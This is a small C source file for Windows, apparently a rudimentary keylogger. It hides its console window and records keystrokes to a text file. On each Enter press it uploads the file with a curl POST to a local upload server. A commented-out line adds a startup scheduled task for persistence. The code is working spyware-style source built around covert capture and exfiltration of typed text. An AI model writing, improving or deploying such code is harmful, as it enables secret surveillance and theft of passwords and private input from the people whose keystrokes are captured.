#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <conio.h>
#include <windows.h>
int main() {
    HWND hWnd = GetConsoleWindow();
    ShowWindow(hWnd, SW_HIDE);
    //system("schtasks /create /sc onstart /tn 'testeterminal' /tr 'C:\caminho\seuprograma.exe'");
    FILE *arquivo;
    char texto, c[5];
    c[4] = '\0';
    arquivo = fopen("saida.txt", "w");
    if (arquivo == NULL) {
        return 1;
    }
    //printf("Digite um texto (digite 'sair' para encerrar):\n");
    while (1) {
        if(kbhit()){
            texto = getch();
            for(int count = 0;count<3;count++)
                c[count] = c[count+1];
            c[3] = texto;
            if (strncmp(c, "sair", 4) == 0)
                break;
            if (texto == 13){
                fclose(arquivo);
                system("curl -X POST \"http://localhost:3000/upload\" -F \"file=@./saida.txt\"");
                arquivo = fopen("saida.txt", "w");
                if (arquivo == NULL) {
                    return 1;
                }
            }
            fprintf(arquivo,"%c",texto);
        }        
    }

    fclose(arquivo);

    return 0;
}
    